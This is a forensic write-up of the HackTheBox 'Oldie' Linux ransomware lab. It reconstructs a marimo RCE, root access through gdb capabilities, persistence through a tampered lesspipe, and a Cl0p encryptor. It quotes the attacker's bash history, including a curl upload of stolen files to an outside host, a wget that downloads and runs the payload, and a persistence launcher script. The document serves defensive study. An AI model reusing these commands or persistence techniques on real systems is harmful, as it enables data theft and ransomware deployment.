---
title: Oldie
date: 2026-12-04
summary: A Linux server running a vulnerable marimo notebook ends up encrypted. The attacker gets root through a gdb capability, hides persistence in lesspipe, ships data out with curl and runs a Cl0p ELF encryptor.
platform: HackTheBox
category: Incident Response / Linux Forensics
image: /uploads/oldie-logo.png
featured: false
tools:
  - UAC triage
  - mactime
  - Timeline Explorer
  - Hybrid Analysis
  - SentinelOne Cl0p ELF decryptor
mitre:
  - T1190
  - T1059.004
  - T1548.001
  - T1554
  - T1036.005
  - T1571
  - T1105
  - T1560.001
  - T1567
  - T1070.004
  - T1486
tags:
  - Digital forensics
  - Sherlock
draft: false
---

|  |  |
| --- | --- |
| **Platform** | Hack The Box (Sherlock) |
| **Lab** | Oldie |
| **Category** | Incident Response / Linux Forensics |
| **Author** | Đặng Đắc Tài |
| **Date** | 04/12/2026 |
| **Victim** | Linux server, user `irek` (`192.168.112.150`) |

***

## 1. TL;DR

A Linux server running the **marimo** Python notebook on `0.0.0.0:2718` was compromised on **15 April 2026**. The vulnerable app points to **CVE-2026-39987**, a pre-auth RCE. The attacker became root by abusing Linux capabilities on **`/usr/bin/gdb`**, planted persistence in **`/usr/bin/lesspipe`** that launches a fake `semanage` binary (C2 **`172.168.40.23:1337`**), uploaded a zip of sensitive files to **`sendit.sh`**, then ran a **Cl0p ELF** encryptor called **`gameover`**.

***

## 2. Scenario

> Applications remain one of the most significant risks to enterprise environments. In a recent incident, a ransomware attack was detected on our client's Linux server, triggering an immediate alert. The affected system was quickly isolated, and a triage process was initiated to begin analysis and support rapid business recovery.

The evidence is a UAC triage collection taken on 18 April 2026: a copy of the file system, live response output and a bodyfile. I built a timeline from the bodyfile with `mactime` and worked through it in Timeline Explorer. All times below are **UTC** (the server itself was set to UTC+2).

***

## 3. Timeline (15 April 2026, UTC)

| Time | Event | Source |
| --- | --- | --- |
| 12:07:50 | `/usr/bin/gdb` metadata changed, probably when its capabilities were set | ctime |
| 14:16:18 | marimo server starts on `0.0.0.0:2718` (PID 2607) | server state file |
| 16:30:36 | `gdb` accessed: privilege escalation to root | atime |
| 16:59:22 | `/etc/selinux/semanage.sh` written | mtime |
| 16:59:51 | `/usr/bin/semanage` written | mtime |
| 17:01:20 | `/usr/bin/lesspipe` modified | mtime |
| 17:03:56 | `apt install curl` | apt log, timeline |
| 17:05:03 | `zip` accessed | atime |
| 17:05:18 | `curl` accessed: exfiltration starts | atime |
| 17:06:30 | `gameover` downloaded | birth time |
| 17:06:39 | `gameover` runs, first ransom notes appear | atime, birth time |

Access times only keep the latest read and are not updated on every read, so the rows that rest on `atime` are weaker evidence than the rest.

***

## 4. Analysis

### First look: the home directory and the ransom note

`irek`'s home directory holds encrypted files with `.C_I_0P` companions, a ransom note, `marimo.log` and a file oddly named `=0.23.0`.

![irek's home directory](/uploads/oldie-01.png)

`=0.23.0` is not a version marker by itself. It contains `pip` output: running `pip install marimo>=0.23.0` without quotes makes the shell treat `>` as a redirect into a file called `=0.23.0`.

The note, `README_C_I_0P.TXT`, gives two email addresses and a Tor chat link:

![Ransom note](/uploads/oldie-02.png)

### Initial access: marimo

**CVE-2026-39987** affects marimo before 0.23.0: the terminal WebSocket endpoint `/terminal/ws` allows remote code execution without authentication ([NVD](https://nvd.nist.gov/vuln/detail/CVE-2026-39987)).

The version evidence is mixed. The installed package metadata is `marimo-0.20.4` (vulnerable), while the server state file reports `0.23.1`, the version `pip` installed a few minutes before 0.20.4 appeared. I could not reconcile the two, and I found no request log showing the exploit itself, so this entry point is an inference.

An application that runs usually leaves a fresh log or state file behind. Filtering the timeline for `marimo` shows `~/marimo.log` and `~/.local/state/marimo/servers/0.0.0.0_2718.json` created together. The JSON records `started_at` **2026-04-15 14:16:18**, the last execution of the app.

![marimo entries in the timeline](/uploads/oldie-03.png)

### Privilege escalation: gdb capabilities

SUID checks are not enough here. UAC's `system/getcap.txt` shows that `gdb` holds `cap_setuid` and `cap_setgid`:

![getcap output](/uploads/oldie-04.png)

A debugger with `cap_setuid` can switch to UID 0 from its embedded Python, a [well-known GTFOBins technique](https://gtfobins.github.io/gtfobins/gdb/). The binary's last access is **16:30:36**:

![gdb access time](/uploads/oldie-05.png)

The files the attacker wrote afterwards (`semanage.sh`, `semanage`, `lesspipe`, `gameover`) are owned by **UID 0 but GID 1000**. That fits a shell that changed its user ID to root while keeping `irek`'s group. The history also shows `rm linpeas.sh`, an enumeration script that flags this kind of misconfiguration.

### Persistence: a tampered lesspipe

Filtering `/usr/bin` for modified files during the attack window surfaces two entries that stand out: `semanage` and `lesspipe`.

![Modified files in /usr/bin](/uploads/oldie-06.png)

`lesspipe` is the preprocessor `less` calls to display archives. One line was added to its `.tar.gz` branch:

![Injected line in lesspipe](/uploads/oldie-07.png)

So viewing a `.tar.gz` with `less` also runs `/etc/selinux/semanage.sh`, which starts the binary in the background:

![semanage.sh](/uploads/oldie-08.png)

```bash
#!/bin/bash
chmod +x /usr/bin/semanage 2>/dev/null
nohup /usr/bin/semanage  >/dev/null 2>&1 &
exit 0
```

The names imitate real SELinux tooling. Hybrid Analysis scores the 30 MB `semanage` binary 100/100 malicious and shows it connecting to **`172.168.40.23:1337`** over TCP:

![Hybrid Analysis network activity](/uploads/oldie-09.png)

### Exfiltration

`irek`'s `.bash_history` records the whole sequence:

![bash history](/uploads/oldie-10.png)

```bash
zip -r gegheiogow.zip htb_stuff_sensitve
curl sendit.sh -T gegheiogow.zip
rm gegheiogow.zip
```

`curl` was installed at 17:03:56 and last accessed at **17:05:18**, which is when the upload began. The archive held the `Important_Stuff/htb_stuff_sensitve` folder: certifications, company overview, subscription plans and user profiles.

### Impact: the encryptor

From the same history, the attacker moved into a folder meant for sound files and fetched the payload:

```bash
cd .local/share/sounds
wget http://sendit.sh/Hi4a7/gameover
chmod +x gameover
./gameover
```

The encryptor's path is **`/home/irek/.local/share/sounds/gameover`**, a statically linked 32-bit ELF. Ransom notes appear across the file system from 17:06:39.

***

## 5. Recovery

The `.C_I_0P` extension matches the Linux variant of Cl0p, whose encryption is flawed. SentinelOne published a [decryptor](https://github.com/SentineLabs/Cl0p-ELF-Decryptor) that reads each `.C_I_0P` key file and writes a `.decrypted_by_S1` copy next to the encrypted file.

One catch: `.bash_history` was written again after encryption, so the original was already readable and the "decrypted" copy came out garbled at the start. Check both versions before replacing anything.

The recovered user profiles show what left the server. The fifth profile, for example, has **6,689** points:

![Recovered user profile](/uploads/oldie-11.png)

***

## 6. IOCs

| Type | Value |
| --- | --- |
| C2 | `172.168.40.23:1337/tcp` |
| Exfiltration | `sendit.sh` |
| Payload URL | `http://sendit.sh/Hi4a7/gameover` |
| `/usr/bin/semanage` SHA-256 | `afc301d270c0c01567cc2205b0974daefc643bcc7a233c21d5350b912120becd` |
| `gameover` SHA-256 | `1c3de9c1624969f1d6d12837147a84aeacdc869e7b674cc885c51ab028371f9f` |
| Persistence | `/usr/bin/lesspipe` (modified), `/etc/selinux/semanage.sh` |
| File artefacts | `*.C_I_0P`, `README_C_I_0P.TXT` |
| Email | `unlock@support-mult.com`, `unlock@rsv-box.com` |
| Onion chat | `http://6v4q5w7di74grj2vtmikzgx2tnq5eagyg2cubpcnqrvvee2ijpmprzqd.onion/remote0/93868e77-1331-411a-9643-dc9ad26a5095?secret=lasalle` |

***

## 7. MITRE ATT&CK

| Technique | Evidence |
| --- | --- |
| T1190 Exploit Public-Facing Application | marimo exposed on `0.0.0.0:2718` |
| T1059.004 Unix Shell | shell commands in `.bash_history` |
| T1548.001 Abuse Elevation Control Mechanism | capabilities on `gdb` |
| T1554 Compromise Host Software Binary | injected line in `lesspipe` |
| T1036.005 Match Legitimate Name or Location | fake `semanage`, payload in `sounds/` |
| T1571 Non-Standard Port | C2 on port 1337 |
| T1105 Ingress Tool Transfer | `wget` of `gameover` |
| T1560.001 Archive via Utility | `zip -r` |
| T1567 Exfiltration Over Web Service | `curl -T` to `sendit.sh` |
| T1070.004 File Deletion | `rm linpeas.sh`, `rm gegheiogow.zip` |
| T1486 Data Encrypted for Impact | Cl0p ELF encryptor |

***

## 8. Lessons learned

**Where I got stuck**

- **Privilege escalation vector.** I could not find it until I checked `getcap.txt`.
- **The tampered system script.** Filtering `/usr/bin` for modified (`m`) entries inside the attack window exposed it.
- **Last execution of the app.** Running an application usually creates a log or state file, so those timestamps answer the question.

**What to take away**

- Audit file capabilities along with SUID bits. `gdb` should never hold `cap_setuid`.
- Ordinary helpers such as `lesspipe` can carry persistence. Verify package files after an incident.
- Patch marimo to 0.23.0 or later, and do not expose notebook servers on `0.0.0.0`.

***

## 9. References

- [NVD: CVE-2026-39987](https://nvd.nist.gov/vuln/detail/CVE-2026-39987)
- [GTFOBins: gdb](https://gtfobins.github.io/gtfobins/gdb/)
- [SentinelLabs: Cl0p ELF decryptor](https://github.com/SentineLabs/Cl0p-ELF-Decryptor)
